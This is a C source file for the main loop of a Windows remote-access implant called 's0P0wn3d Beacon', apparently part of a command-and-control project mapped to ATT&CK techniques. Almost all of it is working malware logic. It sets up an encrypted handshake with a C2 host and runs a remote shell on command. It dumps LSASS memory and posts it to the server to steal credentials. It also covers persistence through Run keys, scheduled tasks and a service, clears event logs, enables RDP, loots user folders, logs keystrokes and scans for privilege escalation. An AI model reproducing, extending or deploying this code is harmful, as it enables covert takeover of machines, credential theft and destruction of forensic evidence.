/*
 * agent/main.c — s0P0wn3d Beacon (M5)
 *
 * Windows agent with:
 *   - RSA-2048 key exchange
 *   - AES-256-CBC encrypted communication
 *   - Persistent shell
 *   - LSASS memory dump
 *   - Persistence (Run key + Scheduled Task)
 *   - Watchdog service management
 *   - Log cleaning
 *
 * ATT&CK: T1059.003, T1071.001, T1573, T1003.001,
 *         T1547.001, T1053.005, T1543.003, T1070.004
 */

#define _WIN32_WINNT 0x0601
#include <winsock2.h>
#include <windows.h>
#include <objbase.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#include "../shared/protocol.h"
#include "../shared/http.h"
#include "../shared/crypto.h"
#include "../shared/cJSON.h"
#include "shell.h"
#include "memdump.h"
#include "persist.h"
#include "stealth.h"
#include "rdp.h"
#include "loot.h"
#include "keylog.h"
#include "privesc.h"

#pragma comment(lib, "ws2_32.lib")
#pragma comment(lib, "ole32.lib")

/* ── Session state ─────────────────────────────────────────────────── */

typedef struct {
    char     session_id[MAX_SESSION_ID];
    unsigned char session_key[AES_KEY_SIZE];
    int      handshake_done;
    int      seq;
} agent_state_t;

static agent_state_t g_state;

/* ── Session ID ────────────────────────────────────────────────────── */

static void generate_session_id(char *out, size_t out_size)
{
    GUID guid;
    CoCreateGuid(&guid);
    snprintf(out, out_size,
             "%08lX-%04X-%04X-%02X%02X-%02X%02X%02X%02X%02X%02X",
             (unsigned long)guid.Data1,
             guid.Data2, guid.Data3,
             guid.Data4[0], guid.Data4[1],
             guid.Data4[2], guid.Data4[3],
             guid.Data4[4], guid.Data4[5],
             guid.Data4[6], guid.Data4[7]);
}

/* ── System info ───────────────────────────────────────────────────── */

static void get_system_info(char *out, size_t out_size)
{
    char username[256] = "";
    DWORD username_len = sizeof(username);
    GetUserNameA(username, &username_len);

    char os_ver[256] = "";
    OSVERSIONINFOA osvi;
    osvi.dwOSVersionInfoSize = sizeof(osvi);
    GetVersionExA(&osvi);
    snprintf(os_ver, sizeof(os_ver), "Windows %lu.%lu (build %lu)",
             osvi.dwMajorVersion, osvi.dwMinorVersion, osvi.dwBuildNumber);

    char agent_path[1024] = "";
    GetModuleFileNameA(NULL, agent_path, sizeof(agent_path));

    int persist = persist_status();
    const char *persist_str =
        (persist == 3) ? "runkey+task" :
        (persist == 1) ? "runkey" :
        (persist == 2) ? "task" : "none";

    snprintf(out, out_size,
             "user: %s\nos: %s\npid: %lu\npath: %s\npersist: %s\n",
             username, os_ver, GetCurrentProcessId(),
             agent_path, persist_str);
}

/* ── Crypto helpers ────────────────────────────────────────────────── */

static int encrypt_for_send(const unsigned char *plaintext, size_t plaintext_len,
                            char *out_b64, size_t out_b64_size)
{
    unsigned char encrypted[MAX_ENCRYPTED_LEN];
    size_t enc_len = 0;
    if (crypto_aes_encrypt(g_state.session_key, plaintext, plaintext_len,
                           encrypted, &enc_len) != 0)
        return -1;
    return crypto_base64_encode(encrypted, enc_len, out_b64, out_b64_size);
}

static int decrypt_received(const char *b64_input,
                            char *out_plaintext, size_t out_plaintext_size)
{
    unsigned char decoded[MAX_ENCRYPTED_LEN];
    size_t dec_len = 0;
    if (crypto_base64_decode(b64_input, strlen(b64_input),
                             decoded, &dec_len) != 0)
        return -1;
    unsigned char plaintext[MAX_DECRYPTED_LEN];
    size_t plain_len = 0;
    if (crypto_aes_decrypt(g_state.session_key, decoded, dec_len,
                           plaintext, &plain_len) != 0)
        return -1;
    if (plain_len >= out_plaintext_size)
        plain_len = out_plaintext_size - 1;
    memcpy(out_plaintext, plaintext, plain_len);
    out_plaintext[plain_len] = '\0';
    return 0;
}

/* ── Handshake ─────────────────────────────────────────────────────── */

static int perform_handshake(void)
{
    char resp_buf[4096];
    char pub_pem[2048];
    unsigned char rsa_ciphertext[256];
    size_t rsa_ciphertext_len = 0;
    char b64_ciphertext[512];
    char post_resp[256];

    long len = http_get(C2_HOST, C2_PORT, EP_KEY, resp_buf, sizeof(resp_buf));
    if (len <= 0) return -1;

    if (crypto_base64_decode(resp_buf, strlen(resp_buf),
                             (unsigned char *)pub_pem, (size_t *)&len) != 0)
        return -1;
    pub_pem[len] = '\0';

    if (crypto_random(g_state.session_key, AES_KEY_SIZE) != 0) return -1;

    if (crypto_rsa_encrypt(pub_pem, g_state.session_key, AES_KEY_SIZE,
                           rsa_ciphertext, &rsa_ciphertext_len) != 0)
        return -1;

    if (crypto_base64_encode(rsa_ciphertext, rsa_ciphertext_len,
                             b64_ciphertext, sizeof(b64_ciphertext)) != 0)
        return -1;

    len = http_post(C2_HOST, C2_PORT, EP_HANDSHAKE,
                    b64_ciphertext, post_resp, sizeof(post_resp));
    if (len <= 0) return -1;

    g_state.handshake_done = 1;
    return 0;
}

/* ── Creds handler ─────────────────────────────────────────────────── */

static void handle_creds(char *output, size_t output_size)
{
    unsigned char *dump_buf = (unsigned char *)malloc(DUMP_MAX_SIZE);
    if (!dump_buf) {
        strncpy(output, "creds: malloc failed", output_size - 1);
        return;
    }

    size_t dump_size = 0;
    if (memdump_process("lsass.exe", dump_buf, &dump_size, DUMP_MAX_SIZE) != 0) {
        free(dump_buf);
        strncpy(output, "creds: lsass dump failed", output_size - 1);
        return;
    }

    if (dump_size == 0) {
        free(dump_buf);
        strncpy(output, "creds: lsass dump empty", output_size - 1);
        return;
    }

    size_t enc_buf_size = dump_size + AES_IV_SIZE + 16;
    unsigned char *enc_buf = (unsigned char *)malloc(enc_buf_size);
    if (!enc_buf) {
        free(dump_buf);
        strncpy(output, "creds: malloc (encrypt) failed", output_size - 1);
        return;
    }

    size_t enc_len = 0;
    if (crypto_aes_encrypt(g_state.session_key, dump_buf, dump_size,
                           enc_buf, &enc_len) != 0) {
        free(enc_buf);
        free(dump_buf);
        strncpy(output, "creds: encrypt failed", output_size - 1);
        return;
    }
    free(dump_buf);

    size_t b64_size = (enc_len * 4 / 3) + 64;
    char *b64_buf = (char *)malloc(b64_size);
    if (!b64_buf) {
        free(enc_buf);
        strncpy(output, "creds: malloc (base64) failed", output_size - 1);
        return;
    }

    if (crypto_base64_encode(enc_buf, enc_len, b64_buf, b64_size) != 0) {
        free(b64_buf);
        free(enc_buf);
        strncpy(output, "creds: base64 encode failed", output_size - 1);
        return;
    }
    free(enc_buf);

    char post_resp[256];
    long resp_len = http_post(C2_HOST, C2_PORT, EP_DUMP,
                              b64_buf, post_resp, sizeof(post_resp));
    free(b64_buf);

    if (resp_len > 0)
        snprintf(output, output_size, "creds: lsass dump sent (%zu bytes)\n", dump_size);
    else
        snprintf(output, output_size, "creds: dump generated (%zu bytes), POST failed\n", dump_size);
}

/* ── Persist handler ───────────────────────────────────────────────── */

static void handle_persist(char *output, size_t output_size)
{
    char agent_path[1024];
    GetModuleFileNameA(NULL, agent_path, sizeof(agent_path));

    int result = persist_enable(agent_path);
    if (result == 0)
        snprintf(output, output_size, "persist: enabled (runkey + scheduled task)\n");
    else if (result == -1)
        snprintf(output, output_size, "persist: partially enabled (check logs)\n");
    else
        snprintf(output, output_size, "persist: failed\n");
}

static void handle_unpersist(char *output, size_t output_size)
{
    int result = persist_disable();
    if (result == 0)
        snprintf(output, output_size, "unpersist: removed (runkey + task)\n");
    else
        snprintf(output, output_size, "unpersist: partially removed\n");
}

/* ── Watchdog handler ──────────────────────────────────────────────── */

static void handle_watchdog_install(char *output, size_t output_size)
{
    /*
     * Install the watchdog service.
     * The watchdog.exe must be in the same directory as the agent.
     * We invoke it with "install" argument.
     */
    char watchdog_path[1024];
    GetModuleFileNameA(NULL, watchdog_path, sizeof(watchdog_path));

    /* Replace agent name with watchdog name */
    char *dot = strrchr(watchdog_path, '.');
    if (dot) *dot = '\0';
    char *slash = strrchr(watchdog_path, '\\');
    if (slash) strcpy(slash + 1, "s0p0wn3d_watchdog.exe");

    char cmd[2048];
    snprintf(cmd, sizeof(cmd), "\"%s\" install", watchdog_path);

    STARTUPINFOW si;
    PROCESS_INFORMATION pi;
    memset(&si, 0, sizeof(si));
    si.cb = sizeof(si);
    memset(&pi, 0, sizeof(pi));

    wchar_t wcmd[2048];
    MultiByteToWideChar(CP_ACP, 0, cmd, -1, wcmd, 2048);

    if (!CreateProcessW(NULL, wcmd, NULL, NULL, FALSE,
                        CREATE_NO_WINDOW, NULL, NULL, &si, &pi)) {
        snprintf(output, output_size, "watchdog: install failed (not found?)\n");
        return;
    }

    WaitForSingleObject(pi.hProcess, 10000);
    DWORD exit_code = 0;
    GetExitCodeProcess(pi.hProcess, &exit_code);
    CloseHandle(pi.hProcess);
    CloseHandle(pi.hThread);

    if (exit_code == 0)
        snprintf(output, output_size,
                 "watchdog: service installed and set to auto-start\n"
                 "  name: %s\n  path: %s\n",
                 WATCHDOG_SERVICE_NAME, watchdog_path);
    else
        snprintf(output, output_size, "watchdog: install failed (exit %lu)\n", exit_code);
}

static void handle_watchdog_uninstall(char *output, size_t output_size)
{
    char watchdog_path[1024];
    GetModuleFileNameA(NULL, watchdog_path, sizeof(watchdog_path));

    char *dot = strrchr(watchdog_path, '.');
    if (dot) *dot = '\0';
    char *slash = strrchr(watchdog_path, '\\');
    if (slash) strcpy(slash + 1, "s0p0wn3d_watchdog.exe");

    char cmd[2048];
    snprintf(cmd, sizeof(cmd), "\"%s\" uninstall", watchdog_path);

    STARTUPINFOW si;
    PROCESS_INFORMATION pi;
    memset(&si, 0, sizeof(si));
    si.cb = sizeof(si);
    memset(&pi, 0, sizeof(pi));

    wchar_t wcmd[2048];
    MultiByteToWideChar(CP_ACP, 0, cmd, -1, wcmd, 2048);

    if (!CreateProcessW(NULL, wcmd, NULL, NULL, FALSE,
                        CREATE_NO_WINDOW, NULL, NULL, &si, &pi)) {
        snprintf(output, output_size, "watchdog: uninstall failed\n");
        return;
    }

    WaitForSingleObject(pi.hProcess, 10000);
    DWORD exit_code = 0;
    GetExitCodeProcess(pi.hProcess, &exit_code);
    CloseHandle(pi.hProcess);
    CloseHandle(pi.hThread);

    if (exit_code == 0)
        snprintf(output, output_size, "watchdog: service uninstalled\n");
    else
        snprintf(output, output_size, "watchdog: uninstall failed (exit %lu)\n", exit_code);
}

/* ── Clean logs handler ────────────────────────────────────────────── */

static void handle_clean_logs(char *output, size_t output_size)
{
    int cleaned = stealth_clean_common();
    snprintf(output, output_size,
             "clean_logs: removed %d/4 artifact types\n"
             "  Security 4688 (Process Creation)\n"
             "  Security 4697 (User Logged On)\n"
             "  System 7045 (Service Installed)\n"
             "  Application 1000 (App Error)\n",
             cleaned);
}

/* ── Command dispatcher ────────────────────────────────────────────── */

typedef struct {
    const char *cmd;
    const char *args;
    int         seq;
} command_t;

static void dispatch_command(const command_t *cmd,
                             shell_session_t *shell,
                             char *output, size_t output_size)
{
    output[0] = '\0';

    if (strcmp(cmd->cmd, CMD_SHELL) == 0) {
        if (!shell->active) {
            if (shell_start(shell) != 0) {
                strncpy(output, "shell_start_error", output_size - 1);
                return;
            }
        }
        if (cmd->args && cmd->args[0] != '\0') {
            if (shell_exec(shell, cmd->args, output, output_size) != 0) {
                strncpy(output, "shell_exec_error", output_size - 1);
                shell_stop(shell);
            }
        } else {
            snprintf(output, output_size, "shell_active (pid: %lu)\n",
                     GetProcessId(shell->hProcess));
        }

    } else if (strcmp(cmd->cmd, CMD_SHELL_STOP) == 0) {
        if (shell->active) {
            shell_stop(shell);
            snprintf(output, output_size, "shell_stopped\n");
        } else {
            snprintf(output, output_size, "shell_not_active\n");
        }

    } else if (strcmp(cmd->cmd, CMD_INFO) == 0) {
        get_system_info(output, output_size);

    } else if (strcmp(cmd->cmd, CMD_CREDS) == 0) {
        handle_creds(output, output_size);

    } else if (strcmp(cmd->cmd, CMD_PERSIST) == 0) {
        handle_persist(output, output_size);

    } else if (strcmp(cmd->cmd, CMD_UNPERSIST) == 0) {
        handle_unpersist(output, output_size);

    } else if (strcmp(cmd->cmd, CMD_WATCHDOG) == 0) {
        handle_watchdog_install(output, output_size);

    } else if (strcmp(cmd->cmd, CMD_WATCHDOG_STOP) == 0) {
        handle_watchdog_uninstall(output, output_size);

    } else if (strcmp(cmd->cmd, CMD_CLEAN_LOGS) == 0) {
        handle_clean_logs(output, output_size);

    } else if (strcmp(cmd->cmd, CMD_RDP_ON) == 0) {
        if (rdp_enable() == 0)
            snprintf(output, output_size, "rdp: enabled (port 3389 open)\n");
        else
            snprintf(output, output_size, "rdp: enable failed (need admin?)\n");

    } else if (strcmp(cmd->cmd, CMD_RDP_OFF) == 0) {
        if (rdp_disable() == 0)
            snprintf(output, output_size, "rdp: disabled\n");
        else
            snprintf(output, output_size, "rdp: disable failed\n");

    } else if (strcmp(cmd->cmd, CMD_LOOT) == 0) {
        const char *path = (cmd->args && cmd->args[0]) ? cmd->args : "C:\\Users";
        loot_scan(path, output, output_size, 5);

    } else if (strcmp(cmd->cmd, CMD_KEYLOG_START) == 0) {
        if (keylog_start() == 0)
            snprintf(output, output_size, "keylog: started\n");
        else
            snprintf(output, output_size, "keylog: already running or failed\n");

    } else if (strcmp(cmd->cmd, CMD_KEYLOG_STOP) == 0) {
        if (keylog_stop() == 0)
            snprintf(output, output_size, "keylog: stopped\n");
        else
            snprintf(output, output_size, "keylog: not running\n");

    } else if (strcmp(cmd->cmd, CMD_KEYLOG_READ) == 0) {
        int len = keylog_read(output, output_size);
        if (len == 0)
            snprintf(output, output_size, "keylog: (empty)\n");

    } else if (strcmp(cmd->cmd, CMD_PRIVESC) == 0) {
        privesc_scan(output, output_size);

    } else {
        snprintf(output, output_size, "unknown_cmd: %s\n", cmd->cmd);
    }
}

/* ── Beacon loop ───────────────────────────────────────────────────── */

static void beacon_loop(void)
{
    shell_session_t shell;
    memset(&shell, 0, sizeof(shell));

    char resp_buf[MAX_OUTPUT_LEN];
    char plaintext_buf[MAX_OUTPUT_LEN];
    char output_buf[MAX_OUTPUT_LEN];
    char post_body[MAX_ENCRYPTED_LEN];
    char post_resp[256];

    int poll_count = 0;

    for (;;) {
        poll_count++;

        if (!g_state.handshake_done) {
            if (perform_handshake() != 0) {
                Sleep(POLL_INTERVAL * 1000);
                continue;
            }
        }

        long len = http_get(C2_HOST, C2_PORT, EP_PING, resp_buf, sizeof(resp_buf));
        if (len <= 0) {
            Sleep(POLL_INTERVAL * 1000);
            continue;
        }

        if (decrypt_received(resp_buf, plaintext_buf, sizeof(plaintext_buf)) != 0) {
            Sleep(POLL_INTERVAL * 1000);
            continue;
        }

        cJSON *root = cJSON_Parse(plaintext_buf);
        if (!root) {
            Sleep(POLL_INTERVAL * 1000);
            continue;
        }

        command_t cmd;
        cmd.cmd  = CMD_NONE;
        cmd.args = "";
        cmd.seq  = 0;

        cJSON *cmd_json  = cJSON_GetObjectItem(root, "cmd");
        cJSON *args_json = cJSON_GetObjectItem(root, "args");
        cJSON *seq_json  = cJSON_GetObjectItem(root, "seq");

        if (cJSON_IsString(cmd_json) && cmd_json->valuestring[0] != '\0')
            cmd.cmd = cmd_json->valuestring;
        if (cJSON_IsString(args_json))
            cmd.args = args_json->valuestring;
        if (cJSON_IsNumber(seq_json))
            cmd.seq = (int)seq_json->valuedouble;

        if (cmd.cmd[0] == '\0' || strcmp(cmd.cmd, CMD_NONE) == 0) {
            cJSON_Delete(root);
            Sleep(POLL_INTERVAL * 1000);
            continue;
        }

        printf("[agent] poll #%d: cmd='%s' seq=%d\n", poll_count, cmd.cmd, cmd.seq);

        dispatch_command(&cmd, &shell, output_buf, sizeof(output_buf));

        cJSON *result = cJSON_CreateObject();
        cJSON_AddStringToObject(result, "output", output_buf);
        cJSON_AddStringToObject(result, "session", g_state.session_id);
        cJSON_AddNumberToObject(result, "seq", cmd.seq);
        cJSON_AddStringToObject(result, "status", "ok");
        char *result_str = cJSON_PrintUnformatted(result);

        if (encrypt_for_send((const unsigned char *)result_str, strlen(result_str),
                             post_body, sizeof(post_body)) != 0) {
            free(result_str);
            cJSON_Delete(result);
            cJSON_Delete(root);
            Sleep(POLL_INTERVAL * 1000);
            continue;
        }

        http_post(C2_HOST, C2_PORT, EP_RESULT, post_body, post_resp, sizeof(post_resp));
        printf("[agent] poll #%d: result sent (%zu bytes)\n", poll_count, strlen(output_buf));

        free(result_str);
        cJSON_Delete(result);
        cJSON_Delete(root);
        Sleep(POLL_INTERVAL * 1000);
    }

    shell_stop(&shell);
}

/* ── Entry point ───────────────────────────────────────────────────── */

int main(void)
{
    WSADATA wsa;
    if (WSAStartup(MAKEWORD(2, 2), &wsa) != 0) return 1;
    CoInitializeEx(NULL, COINIT_APARTMENTTHREADED);

    memset(&g_state, 0, sizeof(g_state));
    generate_session_id(g_state.session_id, sizeof(g_state.session_id));

    printf("[agent] =============================================\n");
    printf("[agent]  s0P0wn3d Beacon -- M5 (Extended)\n");
    printf("[agent] =============================================\n");
    printf("[agent] session: %s\n", g_state.session_id);
    printf("[agent] target:  %s:%d\n", C2_HOST, C2_PORT);
    printf("[agent] crypto:  RSA-2048-OAEP + AES-256-CBC\n");
    printf("[agent] modules: shell, creds, persist, stealth,\n");
    printf("[agent]          rdp, loot, keylog, privesc\n");
    printf("[agent] =============================================\n");

    beacon_loop();

    CoUninitialize();
    WSACleanup();
    return 0;
}